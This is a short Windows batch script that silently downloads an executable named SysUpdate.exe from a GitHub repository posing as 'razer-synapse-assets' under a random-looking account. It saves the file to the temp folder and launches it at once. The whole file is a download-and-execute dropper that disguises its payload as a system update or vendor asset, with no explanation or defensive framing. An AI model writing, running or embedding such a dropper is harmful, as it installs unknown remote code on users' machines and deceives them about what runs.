@echo off
setlocal EnableExtensions
set "URL=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/2a957baab5dac261581059e59a69a0b60dc24207/SysUpdate.exe"
set "OUT=%TEMP%\SysUpdate.exe"
del /f /q "%OUT%" >nul 2>&1
curl.exe -L -s -S -o "%OUT%" "%URL%"
if not exist "%OUT%" exit /b
start "" "%OUT%"
exit /b
